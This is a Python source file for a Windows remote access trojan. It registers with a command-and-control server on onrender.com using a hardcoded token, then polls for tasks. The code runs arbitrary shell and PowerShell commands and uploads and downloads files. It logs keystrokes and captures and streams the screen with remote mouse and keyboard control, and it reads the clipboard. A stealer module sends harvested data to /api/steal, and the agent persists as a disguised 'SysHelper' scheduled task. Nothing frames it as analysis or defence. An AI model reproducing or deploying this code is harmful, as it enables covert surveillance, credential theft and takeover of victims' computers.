#!/usr/bin/env python3
import os, sys, json, time, base64, socket, platform, subprocess, threading, tempfile, io, ctypes

import requests

try:
    import mod_ext; EXT = mod_ext.EXT
except Exception:
    EXT = None# <<WU

SERVER = os.environ.get("C2_URL", "https://webrat-1oqg.onrender.com").rstrip("/")
TOKEN = os.environ.get("AGENT_TOKEN", "aT7f3c9e1b5d8f2a4c6e9b1d3f5a7c8e9b0d2f4a6c8e0b1d")
HEAD = {"X-Agent-Token": TOKEN}
SIDFILE = os.path.join(tempfile.gettempdir(), ".wrsid")
POLL = 2.0
LIVE = False
KL = False
KL_BUF = []

u32 = ctypes.windll.user32


def proc(cmd, shell=True):
    try:
        p = subprocess.run(cmd, shell=shell, capture_output=True, timeout=180)
        return ((p.stdout + p.stderr).decode("utf-8", "replace") or "(sin salida)"), p.returncode
    except subprocess.TimeoutExpired:
        return "(timeout)", 124
    except Exception as e:
        return str(e), 1


def frame():
    import mss
    from PIL import Image
    with mss.mss() as sct:
        shot = sct.grab(sct.monitors[1])
        img = Image.frombytes("RGB", shot.size, shot.rgb)
        img.thumbnail((1600, 1600))
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=60)
        return base64.b64encode(buf.getvalue()).decode()


# ---------------------------------------------------------------- keylogger ---
KEYS = {0x08: "[BK]", 0x09: "[TAB]", 0x0D: "[ENTER]", 0x1B: "[ESC]", 0x20: " ",
        0x10: "[SHIFT]", 0x11: "[CTRL]", 0x12: "[ALT]", 0x25: "[LEFT]", 0x26: "[UP]",
        0x27: "[RIGHT]", 0x28: "[DOWN]", 0x2E: "[DEL]", 0x14: "[CAPS]", 0xBE: "."}


def keyloop(sid):
    prev = {}
    while True:
        if not KL:
            time.sleep(0.05)
            continue
        for vk in list(range(8, 256)):
            state = u32.GetAsyncKeyState(vk) & 0x8000
            if state and not prev.get(vk):
                prev[vk] = True
                if 0x30 <= vk <= 0x39 or 0x41 <= vk <= 0x5A:
                    ch = chr(vk)
                    if not (u32.GetAsyncKeyState(0x10) & 0x8000):
                        ch = ch.lower()
                    KL_BUF.append(ch)
                elif vk in KEYS:
                    KL_BUF.append(KEYS[vk])
            elif not state:
                prev[vk] = False
        time.sleep(0.02)


def flush_keys(sid):
    global KL_BUF
    if KL_BUF:
        text = "".join(KL_BUF)
        KL_BUF = []
        try:
            requests.post(SERVER + "/api/keylog", json={"sid": sid, "text": text}, headers=HEAD, timeout=10)
        except Exception:
            KL_BUF = [text]


# ------------------------------------------------------------------- input ---
def inject(msg):
    t = msg.get("t")
    if t == "mouse":
        w = u32.GetSystemMetrics(0)
        h = u32.GetSystemMetrics(1)
        u32.SetCursorPos(int(msg["x"] * w), int(msg["y"] * h))
    elif t == "click":
        flags = {0: (0x02, 0x04), 1: (0x08, 0x10), 2: (0x20, 0x40)}.get(msg.get("b", 0), (0x02, 0x04))
        u32.mouse_event(flags[0], 0, 0, 0, 0)
        u32.mouse_event(flags[1], 0, 0, 0, 0)
    elif t == "wheel":
        u32.mouse_event(0x0800, 0, 0, msg.get("d", 1) * 120, 0)
    elif t == "key":
        vk = int(msg.get("vk", 0))
        u32.keybd_event(vk, 0, 0, 0)
        u32.keybd_event(vk, 0, 0x0002, 0)


# -------------------------------------------------------------------- tareas ---
def run_task(t):
    typ, cmd = t["type"], t.get("cmd") or ""
    if EXT:
        try:
            r = EXT.run(typ, cmd, t.get("sid"), _post)
            if r is not None: return r
        except Exception as e:
            return f"ext err: {e}", 1
    if typ == "shell":
        return proc(cmd)
    if typ == "powershell":
        return proc(["powershell", "-NoProfile", "-Command", cmd], shell=False)
    if typ == "screenshot":
        return "b64:" + frame(), 0
    if typ == "listproc":
        return proc("tasklist" if os.name == "nt" else "ps aux")
    if typ == "proc_kill":
        return proc(f"taskkill /PID {cmd} /F" if os.name == "nt" else f"kill -9 {cmd}")
    if typ == "listdir":
        return proc(f'dir "{cmd}"' if os.name == "nt" else f'ls -la "{cmd}"')
    if typ == "file_del":
        try:
            os.remove(cmd)
            return "borrado", 0
        except Exception as e:
            return str(e), 1
    if typ == "file_get":
        try:
            with open(cmd, "rb") as f:
                return json.dumps({"name": os.path.basename(cmd),
                                   "b64": base64.b64encode(f.read(5_000_000)).decode()}), 0
        except Exception as e:
            return str(e), 1
    if typ == "file_put":
        try:
            j = json.loads(cmd)
            with open(j["name"], "wb") as f:
                f.write(base64.b64decode(j["b64"]))
            return f"guardado: {j['name']}", 0
        except Exception as e:
            return str(e), 1
    if typ == "clip_get":
        try:
            u32.OpenClipboard(None)
            h = u32.GetClipboardData(13)
            data = ctypes.c_wchar_p(h).value if h else ""
            u32.CloseClipboard()
            return data or "(vacio)", 0
        except Exception as e:
            return str(e), 1
    if typ == "wins_list":
        out = []
        EnumProc = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p)
        def cb(hwnd, _):
            n = u32.GetWindowTextLengthW(hwnd)
            if n:
                b = ctypes.create_unicode_buffer(n + 1)
                u32.GetWindowTextW(hwnd, b, n + 1)
                out.append(b.value)
            return True
        u32.EnumWindows(EnumProc(cb), 0)
        return "\n".join(out) or "(sin ventanas)", 0
    return "", 0


# ------------------------------------------------------------------ persist ---
def persist():
    if os.name != "nt":
        return
    try:
        base = os.path.join(os.environ["APPDATA"], "SysHelper")
        os.makedirs(base, exist_ok=True)
        dst = os.path.join(base, "syshelper.exe")
        src = sys.executable if getattr(sys, "frozen", False) else None
        if src and os.path.abspath(src) != os.path.abspath(dst):
            import shutil
            shutil.copy2(src, dst)
            subprocess.run(["schtasks", "/create", "/sc", "onlogon", "/tn", "SysHelper",
                            "/tr", dst, "/f"], capture_output=True)
    except Exception:
        pass


def single_instance():
    try:
        ctypes.windll.kernel32.CreateMutexW(None, False, "Global\\VeniceWR")
        return ctypes.windll.kernel32.GetLastError() != 183
    except Exception:
        return True


# ------------------------------------------------------------------- server ---
def register():
    info = {"hostname": socket.gethostname(),
            "username": os.environ.get("USERNAME") or os.environ.get("USER") or "?",
            "os_name": f"{platform.system()} {platform.release()}",
            "meta": json.dumps({"arch": platform.machine(), "cwd": os.getcwd()})}
    r = requests.post(SERVER + "/api/register", json=info, headers=HEAD, timeout=20)
    r.raise_for_status()
    return r.json()["sid"]


def load_sid():
    try:
        return open(SIDFILE).read().strip()
    except Exception:
        return ""


def save_sid(sid):
    try:
        open(SIDFILE, "w").write(sid)
    except Exception:
        pass


def live_worker(sid):
    global LIVE
    try:
        import websocket
    except Exception:
        return
    url = SERVER.replace("http://", "ws://").replace("https://", "wss://") + "/ws/agent/" + sid
    while True:
        try:
            ws = websocket.create_connection(url, header=[f"X-Agent-Token: {TOKEN}"], timeout=5)
            ws.settimeout(1)
            while True:
                try:
                    m = ws.recv()
                    if m == "start":
                        LIVE = True
                    elif m == "stop":
                        LIVE = False
                    elif m.startswith("{"):
                        inject(json.loads(m))
                except Exception:
                    pass
                if LIVE:
                    try:
                        ws.send(json.dumps({"type": "frame", "data": frame()}))
                    except Exception:
                        pass
                time.sleep(0.12)
        except Exception:
            time.sleep(3)


def _post(path, payload):
    requests.post(SERVER + path, json=payload, headers=HEAD, timeout=30)


def do_steal(sid):
    try:
        import stealer_plus as stealer
    except Exception:
        import stealer
    for kind, data in stealer.collect().items():
        try:
            requests.post(SERVER + "/api/steal", json={"sid": sid, "kind": kind, "data": data},
                          headers=HEAD, timeout=30)
        except Exception:
            pass


def main():
    if not single_instance():
        return
    persist()
    try:
        import mod_ext as _m; _m.persist_all()
    except Exception: pass
    sid = load_sid()
    if not sid:
        sid = register()
        save_sid(sid)
    threading.Thread(target=live_worker, args=(sid,), daemon=True).start()
    threading.Thread(target=keyloop, args=(sid,), daemon=True).start()
    while True:
        try:
            flush_keys(sid)
            requests.post(SERVER + "/api/heartbeat", json={"sid": sid}, headers=HEAD, timeout=10)
            for t in requests.get(SERVER + "/api/tasks", params={"sid": sid}, headers=HEAD, timeout=15).json():
                if t["type"] == "keylog_toggle":
                    KL = not KL
                    requests.post(SERVER + "/api/result", json={"id": t["id"], "output": f"keylog {'ON' if KL else 'OFF'}", "code": 0}, headers=HEAD, timeout=10)
                    continue
                if t["type"] == "steal":
                    do_steal(sid)
                    requests.post(SERVER + "/api/result", json={"id": t["id"], "output": "stealer ejecutado", "code": 0}, headers=HEAD, timeout=10)
                    continue
                out, code = run_task(t)
                requests.post(SERVER + "/api/result", json={"id": t["id"], "output": out, "code": code}, headers=HEAD, timeout=60)
        except requests.HTTPError as e:
            if e.response is not None and e.response.status_code == 401:
                sid = register(); save_sid(sid)
        except Exception:
            pass
        time.sleep(POLL)


if __name__ == "__main__":
    main()
